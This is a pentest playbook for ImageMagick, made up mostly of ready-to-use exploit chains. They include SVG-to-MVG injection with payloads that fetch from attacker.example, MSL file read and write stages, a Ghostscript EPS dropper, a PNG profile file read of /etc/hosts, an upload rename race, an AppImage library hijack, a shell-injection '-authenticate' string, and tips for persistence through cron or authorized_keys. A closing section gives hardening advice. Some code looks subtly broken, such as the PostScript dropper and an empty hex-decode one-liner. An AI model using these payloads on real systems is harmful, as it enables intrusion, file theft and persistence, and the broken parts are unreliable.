# ImageMagick Pentest Field Playbook

## Scope & entry conditions

| Condition | How to confirm | Blocks which techniques |
|---|---|---|
| Untrusted file reaches `magick` / `convert` / `mogrify` | Upload a benign SVG to the target app; observe server-side conversion logs | All |
| MSL coder enabled | `identify -list format \| grep -i msl` | SVG→MVG→MSL, MSVG race |
| MSVG coder enabled | `identify -list format \| grep -i msvg` | MSVG race |
| SVG coder enabled | `identify -list format \| grep -i svg` | SVG→MVG injection |
| Ghostscript delegate present | `convert -list delegate \| grep -iE 'gs\|ghostscript'` | EPS/PS/PDF dropper, PDF→PS routing |
| `policy.xml` permits SVG/MSL/PS/EPS/PDF | `magick -list policy` | All coder-based techniques |
| Output image is downloadable | Upload a PNG, fetch the processed/derived copy | PNG profile read, MSVG read/write |

## Triage: coders, delegates, policy

**When to use:** first action on any target that accepts images, SVG, PDF, or EPS.

```bash
magick -list policy
identify -list format | grep -E 'SVG|MSL|MSVG|PS|EPS|PDF'
convert -list delegate | grep -iE 'gs|ghostscript'
find / -iname policy.xml 2>/dev/null
find / -iname mime.xml -o -iname delegate.xml 2>/dev/null
```

| Output | Meaning | Next |
|---|---|---|
| `pattern="MSL" rights="none"` | MSL blocked | Drop MSL path; look for MSVG/MSL alternative |
| SVG + GS delegate both allowed | Full chain likely | Go to "SVG → MVG injection" |
| `policy.xml` found in several paths | Fragmentation; effective file unknown | Compare each file's content; the last-loaded wins |

## SVG → MVG injection → msl: execution

**When to use:** target accepts SVG and policy does not deny SVG/MSL, and the app just converts the uploaded file.

**Mechanism:** ImageMagick rasterizes SVG by generating an intermediate MVG script. If the SVG's text is copied into that MVG without normalizing LF *and* CR, an XML-encoded carriage return (`&#13;`) becomes a new MVG line. The `points` attribute of `<polyline>` is copied nearly verbatim, so one attribute yields attacker-controlled MVG commands.

1. Confirm the SVG → MVG path exists (SVG coder enabled, MSVG/PS not required).

```bash
identify -list format | grep -E 'SVG|MSVG'
```

2. Craft the injection SVG. `&#13;` starts the injected MVG line; the `image` primitive with `Over` and quoted URL is the payload primitive:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg width="100px" height="100px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <polyline points="0,0 1,1 &#13;image Over 0,0 100,100 'http://attacker.example/probe.png'"/>
</svg>
```

3. The `image Over X,Y W,H 'URL'` primitive is not HTTP-only — it also reaches internal coders/protocol handlers such as `data:` and `msl:`.

```text
image Over 0,0 100,100 'msl:/tmp/payload.msl'
image Over 0,0 100,100 'data:image/x-eps;base64,<BASE64>'
```

4. If `msl:` is reachable, write the MSL stage to disk, then let the SVG reference it. MSL file:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<image>
  <read filename="label:@/etc/hostname"/>
  <write filename="/tmp/msl_out.png"/>
</image>
```

5. Combine into a single SVG that writes the MSL then loads it (the `write` primitive creates the file; the second injected line executes it):

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg width="100px" height="100px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <polyline points="0,0 1,1 &#13;image Over 0,0 100,100 'msl:/tmp/payload.msl'"/>
</svg>
```

6. Outcome: arbitrary file write with the converter's privileges. Persist by writing to a web root, cron directory, shell init file, or `authorized_keys`.

7. Validate locally before touching the target (no network egress needed):

```bash
magick payload.svg out.png
```

**Difference from classic ImageTragick:** this chain injects MVG lines and pivots into a second-stage MSL script rather than pushing shell metacharacters into a delegate command line.

## Ghostscript delegate as file dropper

**When to use:** EPS/PS/PDF work is delegated to Ghostscript, and the target accepts SVG (injected MVG can load an embedded EPS).

1. Confirm the delegate and Ghostscript version/SAFER mode:

```bash
convert -list delegate | grep -iE 'gs|ghostscript'
gs --version
```

2. Injected MVG can load an embedded EPS dropper:

```text
image Over 0,0 100,100 'data:image/x-eps;base64,<BASE64_EPS>'
```

3. Ghostscript dropper template — create temp file, write MSL bytes, rename to a predictable path:

```
%!PS
/.tempfile (w) file def
/.writestring (<?xml version="1.0"?><image><read filename="label:@/etc/hostname"/><write filename="/tmp/out.png"/></image>) writestring
/.renamefile (/tmp/payload.msl) (r) file renamefile
```

4. The rename target must be writable and predictable (`/tmp/payload.msl`). `.tempfile` also extends the read/write permit lists for that path, so the write succeeds under `SAFER`.

5. Second injected MVG line executes it:

```text
image Over 0,0 100,100 'msl:/tmp/payload.msl'
```

6. Note the operator caveat: under stricter SAFER/`--permit-file-write` settings the operator set differs — enumerate permitted operators in the target's own Ghostscript before assuming the dropper works.

## PDF suffix routing into the PostScript interpreter

**When to use:** target accepts `.pdf` uploads, and you want to know whether a "no PS" policy rule actually blocks PostScript execution.

**Mechanism:** coder selection and delegate content sniffing are separate decisions. A `.pdf` suffix selects ImageMagick's PDF coder, which hands the file to the Ghostscript delegate even when the `PS` module is denied. Ghostscript interprets PostScript content that does not begin with `%PDF-`.

1. Compare the coder policy against the delegate configuration:

```bash
magick -list policy | grep -iE 'PS|EPS|PDF'
convert -list delegate | grep -iE 'gs|ghostscript'
```

2. Precondition for a PS deny rule to matter: both the PDF coder and its Ghostscript delegate must be reachable. A deny on `PS` alone is insufficient.

3. Confirm the effective files on the target (policy.xml, mime.xml, delegate.xml) — names are case-sensitive and multiple copies may exist.

4. Format-disagreement test (optional): craft a file whose leading bytes are a NUL-tolerant PostScript comment while the filename extension stays `.pdf`, e.g. a JPEG XL codestream whose first size byte is `0x25` (`%`), so Ghostscript treats the first line as a PostScript comment. The goal is to show the extension/content disagreement; it does not generalize to any `.pdf` upload.

## PNG tEXt profile chunk → arbitrary file read

**When to use:** the target decodes uploads with ImageMagick and returns a re-encoded image (avatar, thumbnail, preview) that the attacker can download. Affects builds with the profile-as-filename behavior (reported on 7.1.0-49, CVE-2022-44268).

**Mechanism:** a PNG `tEXt` chunk whose keyword is `profile` is treated as a *filename*; ImageMagick reads that file and attaches its content as a raw profile. When the app writes a new image (resize/thumbnail/convert), the profile is carried into the output.

1. Preconditions (all three): decode via `convert`/`magick`/`mogrify` or a binding; a processed copy is downloadable; the ImageMagick process can read the target file.

2. Build the payload and reproduce the server behaviour locally:

```bash
pngcrush -text a "profile" "/etc/hosts" input.png   # writes pngout.png
exiv2 -pS pngout.png                               # tEXt chunk listed
convert pngout.png processed.png                   # what the vulnerable backend does
identify -verbose processed.png                    # hex blob under "Raw profile type"
python3 -c 'print(bytes.fromhex(" ").decode("utf-8"))'
```

3. Black-box test: upload `pngout.png` to the resize/convert endpoint, download the processed copy, run `identify -verbose` on it. A raw profile containing hex-encoded file content confirms the read.

4. Absence of a profile does not clear the target: it may use a different processing path, lack permission on the file, or strip metadata. Retry with other readable paths (`/etc/passwd`, app config).

5. Denial-of-service variant: a profile value of `-` makes ImageMagick read the profile from standard input, hanging the conversion (CVE-2022-44267).

```bash
pngcrush -text a "profile" "-" input.png
```

## Validate → optimize → reopen race (atomic replacement)

**When to use:** the pipeline validates uploaded bytes, then later reopens the same temporary path by name (optimizers such as `jpegoptim`, or a later `magick`/`convert` call). Look for a validate/optimize/reopen sequence.

**Mechanism:** an already-open parser descriptor keeps reading the old inode, so the replacement must be an **atomic rename**, not a truncate-in-place. A later open *by pathname* sees the new file.

1. Map the pipeline: which component validates, which optimizes, which reopens by path, and what the final store step writes.

2. Slow the validator: a progressive JPEG padded with many APP markers makes optimization slow enough to win a race against a concurrent upload.

3. Replace the pending path atomically with your own SVG/PS payload. The new name must be attacker-influenced (e.g. `.msvg`) to steer coder selection:

```bash
cp payload.svg /path/to/pending.msvg.mv
mv -f /path/to/pending.msvg.mv /path/to/pending.msvg   # atomic rename
```

4. Naming it `.msvg` forces ImageMagick's internal MSVG parser instead of librsvg. Inside that SVG, reference MSL:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg width="100px" height="100px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="msl:/tmp/payload.msl"/>
</svg>
```

5. MSL stage: `label:@` reads a text file, `<write>` emits an output image:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<image>
  <read filename="label:@/etc/hostname"/>
  <write filename="/tmp/output"/>
</image>
```

6. Second replacement before the app's final store step makes the app publish an image containing the previously read data instead of leaving the result at an unknown server path — a post-validation read/write primitive, not a Ghostscript escape.

7. Preconditions: attacker-influenced pathname, writable directory, `MSVG`/`MSL` coders allowed, delegate behavior unchanged.

## AppImage working-directory library/config hijack

**When to use:** the host runs an ImageMagick **AppImage** (≤ 7.1.1-35) and a higher-privileged job changes into a lower-privileged writable directory before invoking it. Fixed in 7.1.1-36 (CVE-2024-41817). Native packages with the same version are not affected evidence.

**Mechanism:** the `AppRun` wrapper builds `LD_LIBRARY_PATH` / `MAGICK_CONFIGURE_PATH` with empty entries; an empty entry means "current working directory", so a shared library or config file planted in the CWD is loaded.

1. Triage statically — do **not** run `magick` from an untrusted directory to check the version; execution is the dangerous step.

```bash
file /path/to/magick.AppImage
ls -la /path/to/magick.AppImage
strings -a /path/to/magick.AppImage | grep -iE 'LD_LIBRARY_PATH|MAGICK_CONFIGURE_PATH'
```

2. Find the privileged caller:

```bash
grep -RInE 'cd .*&&.*(magick|convert|identify)|AppRun' /etc/cron* /etc/systemd/system /usr/local/bin 2>/dev/null
```

3. Confirm the privileged execution path really changes into the attacker-writable directory (e.g. `cd /path/to/images && magick identify`), and that the directory is writable by the lower-privileged user.

4. Payloads: drop `libsomething.so` (or a `policy.xml`/`delegates.xml`/`magick/*.xml` config) into the CWD; LD_PRELOAD-style hijack is out of scope for `LD_LIBRARY_PATH` but a malicious `policy.xml` weakens policy and a malicious `.so` gives code execution as the privileged identity.

5. Preconditions: AppImage packaging (not a native distro package), the specific wrapper's path-building behavior, writable CWD, and an actual privileged invocation from that CWD.

## Scheduled privileged conversion of lower-privileged uploads

**When to use:** a cron job / timer / systemd unit runs `mogrify`/`convert` over an upload directory as a higher-privileged identity, and the upload directory is writable by a lower-privileged user.

**Mechanism:** files are selected by directory contents under the helper's identity; in affected builds an SVG/MSL file reaching the PDF delegate can supply an unsafe `-authenticate` value that is interpolated into the delegate command line, giving shell command injection (CVE-2020-29599).

1. Enumerate the job passively — do not process an untrusted image to test:

```bash
systemctl list-timers --all | grep -iE 'magick|convert|upload|image'
grep -RInE 'mogrify|convert|magick' /etc/cron* /etc/systemd/system /usr/local/bin 2>/dev/null
ls -ld /var/www/uploads /srv/uploads 2>/dev/null
```

2. Confirm the actual `RunAs`/cron user, the wildcard usage (`mogrify -format png *.*`), and directory ownership/permissions.

3. Confirm the ImageMagick package and vendor patch status, the active MSL/PDF coder policy, and delegate configuration:

```bash
magick -version
dpkg -l | grep -i imagemagick
convert -list delegate | grep -iE 'gs|pdf'
magick -list policy | grep -iE 'MSL|PDF|PS'
```

4. Deliverable to leave for the report (exact string must be confirmed against the target's delegate line — the delegate is built with an unsanitized auth value):

```text
read filename="https://attacker.example/x.pdf" authenticate="; id > /tmp/pwned; #"
```

5. A wildcard, a writable directory, or a version string alone does not prove the path — verify the delegate command construction and that the auth value reaches it.

## Hardening and policy authoring

**When to use:** reporting guidance and remediation for the target team.

| Topic | Guidance |
|---|---|
| Denylist vs allowlist | Denylist (deny `PS`, `EPS`, `MSL`, ...) is legacy. Since 6.9.7-7 use an allowlist: deny all coders, then grant only the needed ones. |
| Case sensitivity | Policy patterns are case sensitive — coder/module names must be upper-cased, or the rule silently fails to match. |
| Resource limits | Set explicit width/height/area/memory/disk/time limits in `policy.xml` to blunt DoS. |
| Policy fragmentation | Locate the *active* file: `find / -iname policy.xml`; multiple copies conflict and later-loaded values win. |
| Verification | `identify -list policy` (or `magick -list policy`) shows the effective policy actually loaded. |
| Delegate removal | Disable the Ghostscript delegate in `delegates.xml` if EPS/PS is not needed. |
| Rasterizer choice | Prefer a dedicated SVG rasterizer (librsvg) over full ImageMagick + Ghostscript for untrusted SVG. |
| Sandbox | Run conversions under `nsjail` / `firejail` / container with read-only FS and a restricted tmpdir. |
| Output hygiene | Strip metadata/profiles from re-encoded output to kill the tEXt-profile read primitive. |

Restrictive starter policy shape (adapt to the app's real needs):

```xml
<policymap>
  <policy domain="resource" name="memory" value="256MiB"/>
  <policy domain="resource" name="map" value="512MiB"/>
  <policy domain="resource" name="width" value="16KP"/>
  <policy domain="resource" name="height" value="16KP"/>
  <policy domain="resource" name="area" value="128MP"/>
  <policy domain="resource" name="disk" value="1GiB"/>
  <policy domain="coder" rights="none" pattern="*"/>
  <policy domain="coder" rights="read|write" pattern="PNG"/>
  <policy domain="coder" rights="read|write" pattern="JPEG"/>
  <policy domain="coder" rights="read|write" pattern="GIF"/>
  <policy domain="coder" rights="none" pattern="PS"/>
  <policy domain="coder" rights="none" pattern="EPS"/>
  <policy domain="coder" rights="none" pattern="PDF"/>
  <policy domain="coder" rights="none" pattern="MSL"/>
  <policy domain="coder" rights="none" pattern="MSVG"/>
  <policy domain="coder" rights="none" pattern="SVG"/>
  <policy domain="delegate" rights="none" pattern="gs"/>
</policymap>
```

Confirm the active file and re-read it after edits:

```bash
magick -list policy
```

## Technique index

| Technique | Trigger | Primitive | CVE / note |
|---|---|---|---|
| SVG → MVG injection | SVG accepted, SVG coder allowed | `&#13;` in `polyline points` | MVG line injection |
| SVG → MVG → MSL exec | MSL coder allowed | `msl:/tmp/payload.msl` + MSL `<write>` | file write → RCE |
| GS delegate dropper | EPS/PS/PDF delegated | `.tempfile`/`writestring`/`renamefile` in EPS | file dropper |
| PDF → Ghostscript routing | `.pdf` upload | content not starting `%PDF-` | PS deny bypass |
| PNG tEXt profile read | re-encoded output downloadable | `tEXt` keyword `profile` | CVE-2022-44268 |
| PNG profile stdin DoS | profile value `-` | stdin read | CVE-2022-44267 |
| Validate/optimize/reopen race | reopen by pathname | atomic `mv` to `.msvg` | MSVG → MSL read/write |
| AppImage CWD hijack | AppImage ≤7.1.1-35, privileged job in writable dir | empty `LD_LIBRARY_PATH`/`MAGICK_CONFIGURE_PATH` entry | CVE-2024-41817 |
| Scheduled privileged conversion | cron/systemd runs `mogrify` as higher priv | unsafe `-authenticate` → delegate shell | CVE-2020-29599 |
